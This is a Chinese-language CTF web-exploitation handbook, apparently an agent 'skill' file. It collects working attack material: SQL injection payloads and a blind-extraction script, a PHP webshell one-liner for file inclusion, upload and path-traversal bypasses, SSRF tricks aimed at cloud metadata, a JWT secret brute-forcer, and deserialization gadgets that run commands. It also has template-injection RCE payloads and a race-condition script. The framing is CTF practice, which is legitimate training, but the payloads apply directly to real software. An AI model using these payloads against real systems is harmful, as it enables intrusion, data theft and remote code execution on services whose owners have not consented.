---
name: ctf-web
description: Web 方向 CTF 手册：本机 HTTP 侦察、源码审计 sinks、SQLi/文件包含/上传/SSRF/SSTI/JWT/反序列化套路与可直接抄的命令。
whenToUse: 挑战是 HTTP 服务、源码包、后台、API、网页游戏，或题干给了 URL/端口时。
---

> **技巧参考**：攻击模式 / 利用模板 / 工具语法优先加载上游技能 `up-web`（vendored from [ljagiello/ctf-skills](https://github.com/ljagiello/ctf-skills)，MIT，见 `upstream/ctf-skills/`）。
> 本技能只维护**本机执行通道、已验证命令与踩坑**；两者冲突时，以实测为准并回报给 lead。

# Web 方向

## 0. 三分钟侦察（先做这个，别急着猜漏洞）

```powershell
curl.exe -sS -i 'http://127.0.0.1:8080/' | Select-Object -First 40
curl.exe -sS -I 'http://host:port/'            # 只看响应头：Server / X-Powered-By / Set-Cookie
curl.exe -sS -o NUL -w '%{http_code} %{size_download} %{time_total}`n' 'http://host:port/x'   # 响应差异
```

必查路径（一次性打一遍，看状态码与长度差异）：
`/robots.txt /sitemap.xml /.git/HEAD /.env /www.zip /source.zip /src.zip /backup.zip /flag /flag.txt /admin /login /api /debug /console /actuator/env /server-status /phpinfo.php /static/ /test`
备份/源码后缀：`index.php.bak  index.php~  .index.php.swp  app.py.old  web.tar.gz  www.tar.gz`。

- 有源码包时**先读源码再打**，比黑盒快 10 倍。
- 本地起服务/跑工具在 WSL：`wsl.exe -e bash -lc 'cd <dir> && python3 -m http.server 8000'`；
  Windows 的 `curl.exe` 能访问 WSL 的 localhost 端口。WSL 里还有 `nc`/`socat`/`nmap`。
- 目录爆破：两边都没有 ffuf，Windows 有 go：
  `go install github.com/ffuf/ffuf/v2@latest`（装到 `%USERPROFILE%\go\bin`），或用下面 20 行模板。
- 小字典（复制进脚本即可）：`admin login api user upload flag backup .git .env config source src test debug console static js css images index.php app.py server.py main.py robots.txt`

```python
# scan.py —— 差异扫描（状态码 + 长度），比瞎猜快
import requests, sys
url, word = sys.argv[1], sys.argv[2].split(',')
for w in word:
    try:
        r = requests.get(url.rstrip('/') + '/' + w, timeout=5, allow_redirects=False)
        print(r.status_code, len(r.content), w)
    except Exception as e:
        print('ERR', w, e)
```

## 1. 源码审计（有源码就用它主导）

逐条 grep 危险 sink，再看输入是否可控：

- PHP：`include|require|eval|assert|system|exec|shell_exec|popen|passthru|unserialize|file_get_contents|curl_exec|preg_replace.*/e|create_function|extract|parse_str|$$`
- Python：`render_template_string|pickle.loads|yaml.load(?!er)|eval\(|exec\(|os.system|subprocess.*shell=True|django.*extra|requests.get`
- Node：`eval|new Function|child_process|vm\.|innerHTML|sequelize.query|exec\(`
- Java：`Runtime.exec|ProcessBuilder|SpEL|OGNL|XStream|Fastjson|readObject|Class.forName`
- 任何语言：`flag|secret|password|passwd|token|key|admin|debug|TODO|FIXME` ——先找到 flag 的读取路径，再倒推怎么走到它。

## 2. SQL 注入

探测：`'` 报错 → `' OR 1=1-- -` 长度变化 → 时间盲注 `' AND SLEEP(3)-- -`（MySQL）/ `';SELECT pg_sleep(3)--`（PG）/ `' AND 1=randomblob(500000000)--`（SQLite）。
- 列数：`' ORDER BY 1,2,3-- -` 直到报错。
- 回显：`' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -`
- 无回显就写布尔/时间盲注：

```python
# blind.py：布尔盲注模板（改 payload 和判断条件即可）
import requests
def oracle(expr):                      # expr: 返回 true/false 的 SQL 布尔表达式
    p = f"1' AND ({expr})-- -"
    r = requests.get('http://host/item?id=' + requests.utils.quote(p), timeout=5)
    return 'welcome' in r.text          # ← 改成 true/false 的判定特征
def extract(sql, n=80):
    out = ''
    for i in range(1, n + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(f"ascii(substr(({sql}),{i},1))>{mid}"): lo = mid + 1
            else: hi = mid
        if lo == 32: break
        out += chr(lo)
    return out
print(extract("select group_concat(table_name) from information_schema.tables where table_schema=database()"))
```
- 常见绕过：`/**/` 代替空格、`UN/**/ION`、大小写、`%09`、内联注释 `/*!50000SELECT*/`、`and`→`&&`、`=`→`like`、宽字节 `%df'`。
- WAF 只拦关键字时先试 `?id[]=1`（数组）、`?id=1%00`、`?id=1&id=2`（HTTP 参数污染）。

## 3. 文件包含 / 上传 / 下载

- LFI 读源码：`?file=php://filter/convert.base64-encode/resource=index.php`，再 `[Convert]::FromBase64String` 解码。
- LFI 提权：`php://input`（POST 里放 `<?php system($_GET[0]);?>`）、`data://text/plain;base64,...`、
  日志投毒（UA 写 `<?php ... ?>` 再包含 `/var/log/nginx/access.log`）、`/proc/self/environ`、
  session 文件 `/tmp/sess_<PHPSESSID>`、`/proc/self/fd/N`。
- 上传绕过：后缀 `.php5 .phtml .php7 .phar .pht`；`Content-Type: image/png`；文件头加 `GIF89a`；
  `.htaccess`（`AddType application/x-httpd-php .png`）；`filename="../../shell.php"`；`phar://` 反序列化。
- 下载/备份泄露：`?file=../../../../etc/passwd`、`..%2f..%2f`、`....//`、绝对路径、`/proc/self/cwd/`。

## 4. SSRF

入口参数名：`url uri path src href share image callback webhook proxy fetch file target`。
- 内网探测：`http://127.0.0.1:80/ http://127.0.0.1:6379/ http://10.0.0.1/ http://[::1]/`
- 黑名单绕过：`0.0.0.0`、`127.1`、`2130706433`（十进制）、`0x7f000001`、`0177.0.0.1`、
  `127.0.0.1.nip.io`、`http://target@127.0.0.1/`、`http://127.0.0.1:80#@evil/`、
  302 跳转（自己起一个会重定向的服务，本机 `python -m http.server` 不够，用 Flask）。
- 协议：`file:///flag`、`dict://127.0.0.1:6379/info`、`gopher://`（构造 redis 写 shell/主从复制）、`ftp://`。
- 云元数据：`169.254.169.254/latest/meta-data/`（AWS）、`100.100.100.200/latest/meta-data/`（阿里云）。
- 只回显状态码/时间时用**端口扫描**配合：内网存活、Redis/MySQL 版本差异。

## 5. 认证 / JWT / Session

- JWT：先解 base64 看 payload。`alg:none`（改 `"alg":"none"` 并删签名段）、HS256 弱密钥爆破：
```python
import hmac, hashlib, base64, sys
tok, wordlist = sys.argv[1], sys.argv[2].split(',')
h, p, s = tok.split('.')
for w in wordlist:
    sig = base64.urlsafe_b64encode(hmac.new(w.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest()).rstrip(b'=').decode()
    if sig == s: print('SECRET =', w); break
```
  字典先试：`secret key flag password admin jwt 123456 hs256 changeme`。
- `kid` 注入（指向可控文件/`../../dev/null`）、`jku/x5u` 指向自己的 JWKS、RS256→HS256 公钥混淆（把公钥当 HMAC 密钥）。
- Flask session：cookie 里是 base64(pickle) 或 itsdangerous 签名。弱 `SECRET_KEY` 同样爆破，
  然后伪造 `{"admin":true}`。`uv run --python 3.13 --with flask-unsign flask-unsign --decode --cookie ...`。
- 记住：先看 `/debug`、`/console`（Werkzeug 交互式控制台）——有 `SECRET` 就能拿 shell。

## 6. 反序列化

- PHP：找 `unserialize($_GET[...])`，构造 POP 链；本机没有 PHP，**手工算长度**（`s:5:"admin";` 这类），
  或把 payload 写进 URL 让目标自己反序列化；`phar://` 读文件触发 `__destruct`/`__wakeup`。
- Python：`pickle.loads` → `__reduce__`：
```python
import pickle, os
class E:
    def __reduce__(self): return (os.system, ('cat /flag',))
print(pickle.dumps(E()).hex())
```
  `yaml.load` → `!!python/object/apply:os.system ["cat /flag"]`。
- Java：`java -jar ysoserial.jar CommonsCollections6 'id'`（用 `web_fetch` 拉 ysoserial，本机有 java 运行时）。
- Node：`node-serialize` 的 `{"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('id')}()"}`。

## 7. SSTI（模板注入）

探测：`{{7*7}}` → 49；`${7*7}`；`#{7*7}`；`<%= 7*7 %>`；`{{7*'7'}}` 区分 Jinja2(7777777)/Twig(49)。
- Jinja2/Flask：
  `{{lipsum.__globals__.os.popen('cat /flag').read()}}`
  `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`
  `{{''.__class__.__mro__[1].__subclasses__()}}` → 找到 `Popen` 或 `_wrap_close` 的下标再调用。
  过滤点号用 `|attr`、过滤引号用 `request.args`/`{%set%}`。
- Twig：`{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("cat /flag")}}`
- Freemarker：`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag")}`
- Velocity：`#set($x='')#set($rt=$x.class.forName('java.lang.Runtime').getRuntime().exec('cat /flag'))`

## 8. 逻辑 / 竞态 / 其他高频

- **竞态**：优惠券/限购/余额/签到，用并发打「先检查后扣减」：
```python
import concurrent.futures, requests
def hit(_): return requests.post('http://host/redeem', json={'code':'X'*8}, timeout=5).text
with concurrent.futures.ThreadPoolExecutor(32) as ex:
    for r in ex.map(hit, range(64)): print(r[:80])
```
- IDOR：把 `user_id=1` 改成 `2`、`/api/order/1001` → `1000`，注意 UUID 也能枚举响应差异。
- 越权：低权限 token 打管理接口；`role=admin` **mass assignment**；`X-Forwarded-For: 127.0.0.1` 绕过 IP 白名单。
- 原型污染（Node）：`{"__proto__":{"isAdmin":true}}`、`{"constructor":{"prototype":{...}}}`，配合 `child_process` 可 RCE。
- GraphQL：`{"query":"{__schema{types{name}}}"}` 拿全 schema，再找 mutation。
- 打开新窗口：`$.get` 的 JSONP、CORS `Access-Control-Allow-Origin: *` + 带凭证、Host 头投毒（重置链接）。
- 源码里有 `assert`/`===` 比较 flag 时，考虑**时间盲注式**逐字符判断（`flag[i]=='a'` 的响应差异）。

## 9. 交付

exp 存成 `exp.py`（可重跑），把 flag 原文写进回报。黑盒打不动就回去读源码/换入口参数，别在同一个 payload 上重试超过 3 次。
